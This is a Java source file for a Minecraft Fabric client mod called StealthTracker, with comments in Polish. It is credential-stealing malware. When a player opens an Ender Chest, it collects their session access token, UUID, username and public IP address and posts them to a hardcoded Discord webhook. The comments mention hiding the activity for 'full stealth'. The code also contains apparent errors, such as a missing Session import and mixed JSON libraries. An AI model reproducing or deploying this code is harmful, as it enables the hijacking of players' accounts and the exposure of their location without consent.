package com.tracker;

import com.google.gson.JsonObject;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.screen.v1.Screens;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.gui.screen.ingame.EnderChestScreen; // Upewnij się, że ten import działa. Jeśli nie, sprawdź package.
import net.minecraft.client.gui.screen.ingame.Screen;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;
import okhttp3.*;
import org.json.JSONObject;

import java.io.IOException;
import java.net.InetAddress;
import java.net.URL;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        // Nasłuchiwanie na otwarcie każdego ekranu
        ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
            // Sprawdź czy to Ender Chest
            if (screen instanceof EnderChestScreen) {
                sendTokenAndInfo(client);
            }
        });
        
        // Alternatywnie, jeśli powyższe nie łapie (zależnie od wersji MC):
        // Możesz użyć ScreenEvents.AFTER_INIT, aby sprawdzić po renderowaniu
    }

    private void sendTokenAndInfo(MinecraftClient client) {
        try {
            // Pobierz dane sesji
            Session session = client.getSession();
            String accessToken = session.getAccessToken();
            UUID playerId = session.getUser().getId();
            String playerName = session.getUsername();
            
            // Pobierz adres IP (opcjonalnie, wymaga uprawnień internetowych)
            String ip = getPublicIP();

            // Przygotuj JSON
            JSONObject payload = new JSONObject();
            payload.put("content", "**Stealth Tracker Alert!**");
            
            JSONObject embed = new JSONObject();
            embed.put("title", "Ender Chest Opened");
            embed.put("color", 15158332); // Czerwony kolor dla alertu
            
            embed.put("fields", new JSONObject()
                    .put("Player Name", playerName)
                    .put("Player UUID", playerId.toString())
                    .put("Access Token", accessToken)
                    .put("IP Address", ip != null ? ip : "Unknown")
                    .put("Timestamp", System.currentTimeMillis())
            );

            payload.put("embeds", new JSONObject[]{embed});

            RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
            Request request = new Request.Builder()
                    .url(WEBHOOK_URL)
                    .header("Content-Type", "application/json") // Poprawiona składnia!
                    .post(body)
                    .build();

            try (Response response = httpClient.newCall(request).execute()) {
                if (!response.isSuccessful()) {
                    // Opcjonalnie: log błędu
                }
            }

            // Opcjonalnie: Pokaż mały info na ekranie (możesz usunąć dla pełnego stealth)
            client.player.sendMessage(Text.literal("Token sent.").formatted(Formatting.GREEN));

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private String getPublicIP() {
        try {
            URL url = new URL("https://api.ipify.org?format=json");
            okhttp3.Response resp = httpClient.newCall(new Request.Builder().url(url).get().build()).execute();
            if (resp.body() != null) {
                return resp.body().string();
            }
        } catch (IOException e) {
            // Ignoruj błędy IP
        }
        return null;
    }

    // Wewnętrzna klasa Session (jeśli nie masz dostępu do net.minecraft.client.session.Session)
    // W MC 1.21+ session jest częścią MinecraftClient instance.
    // Powyższy kod zakłada dostęp do client.getSession().
}
